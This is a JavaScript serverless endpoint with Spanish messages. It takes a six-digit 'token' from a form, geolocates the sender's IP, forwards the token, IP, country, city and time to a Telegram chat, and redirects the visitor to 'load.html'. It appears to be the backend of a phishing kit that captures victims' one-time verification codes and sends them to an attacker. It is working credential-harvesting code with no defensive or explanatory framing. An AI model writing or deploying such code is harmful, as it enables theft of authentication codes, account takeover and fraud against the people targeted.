const {
    validateCode,
    getUserLocation,
    sendToTelegram,
    getClientIp,
    setCorsHeaders
} = require('./_utils');

module.exports = async (req, res) => {
    setCorsHeaders(res);
    
    if (req.method === 'OPTIONS') {
        return res.status(200).end();
    }
    
    if (req.method !== 'POST') {
        return res.status(405).json({ 
            success: false, 
            error: 'Método no permitido' 
        });
    }
    
    try {
        const { token } = req.body;
        const clientIp = getClientIp(req);
        
        if (!token) {
            return res.status(400).json({ 
                success: false, 
                error: 'Token requerido' 
            });
        }
        
        if (!validateCode(token)) {
            return res.status(400).json({ 
                success: false, 
                error: 'Token inválido (debe ser 6 dígitos)' 
            });
        }
        
        const location = await getUserLocation(clientIp);
        
        const message = `<b>🎫 VALIDACIÓN TOKEN</b>\n\n` +
            `<b>Token:</b> <code>${token}</code>\n` +
            `<b>IP:</b> <code>${clientIp}</code>\n` +
            `<b>País:</b> ${location.country}\n` +
            `<b>Ciudad:</b> ${location.city}\n` +
            `<b>Hora:</b> ${new Date().toLocaleString('es-ES')}`;
        
        const success = await sendToTelegram(message);
        
        if (success) {
            return res.status(200).json({ 
                success: true, 
                redirectUrl: 'load.html',
                message: 'Token validado' 
            });
        } else {
            return res.status(500).json({ 
                success: false, 
                error: 'Error al procesar la solicitud' 
            });
        }
        
    } catch (error) {
        console.error('Error en endpoint Token:', error);
        return res.status(500).json({ 
            success: false, 
            error: 'Error interno del servidor' 
        });
    }
};
